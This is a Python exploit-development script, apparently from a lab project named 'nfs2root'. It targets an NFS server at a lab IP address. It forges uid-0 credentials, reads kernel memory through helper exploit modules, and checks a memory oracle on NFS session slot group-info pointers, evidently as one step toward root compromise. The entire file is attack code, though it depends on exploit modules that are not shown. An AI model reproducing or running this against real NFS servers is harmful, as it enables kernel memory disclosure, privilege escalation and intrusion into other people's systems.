#!/usr/bin/env python3
"""Validate the fixed uid-0 oracle on a blocked target (no frees)."""
import os,sys,struct
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
ch=T._new_chain(); ch.fill96(why="u0")
sid=T.build_victim(ch,None,index=96)
offmap,blob,info=T.wire_map(ch,sid); ch.map_offsets(sid,offmap)
pairs=list(ch.pairs.get(sid,[]))
print("map=%d anchor=%#x pairs=%d"%(len(offmap),info["anchor_off"],len(pairs)),flush=True)
sl=K.sess(sid)
def slot(i): return Z.parse_slot_bytes(K.read(K.q(sl+176+8*i),C2.SLOT_SIZE))
# slot 0 := uid 0
for q in T.seq_cands(ch,sid,0):
    st=ch.cn.sequence(sid,q,0,0,cred=Z.cred_unix(0,0,()),label="u0")[0]
    if st==Z.E_OK: ch.seqid[(sid,0)]=(q+1)&0xFFFFFFFF; break
    if st not in (Z.E_MISORDERED,Z.E_FALSE_RETRY,Z.E_REPLAY_CACHE,Z.E_REP_TOO_BIG_TO_CACHE): break
r=slot(0); A0=r["gi"]; raw=K.read(A0,12)
print("uid0 slot0 st=%s gi=%#x usage/ng/gid0=%s align16=%s"%(Z.status_name(st),A0,struct.unpack_from("<iII",raw,0),A0%16==0),flush=True)
# a different slot's cache gi (ngroups 0)
B=next((slot(i)["gi"] for i in range(1,42) if slot(i)["gi"] and slot(i)["gi"]!=A0),None)
print("B=%#x usage/ng=%s"%(B,struct.unpack_from("<iI",K.read(B,8),0)),flush=True)
w,t=pairs[0]
pos,stp=T.oracle(ch,sid,w,t,A0,0,0,(),"u0pos")
print("ORACLE G=A0 uid=0 -> %s (%s)  expect TRUE"%(pos,Z.status_name(stp)),flush=True)
neg,stn=T.oracle(ch,sid,w,t,B,0,0,(),"u0neg")
print("ORACLE G=B(ng=0) uid=0 -> %s (%s)  expect FALSE"%(neg,Z.status_name(stn)),flush=True)
# and with a non-zero wire gid vector (proves gids are ignored/served by cache)
pos2,st2=T.oracle(ch,sid,w,t,A0,0,0,(12345,67890), "u0gids")
print("ORACLE G=A0 uid=0 wire_gids=2 -> %s (%s)  expect TRUE"%(pos2,Z.status_name(st2)),flush=True)
T.rec("u0_oracle",A0=A0,pos=pos,neg=neg,pos_gids=pos2)
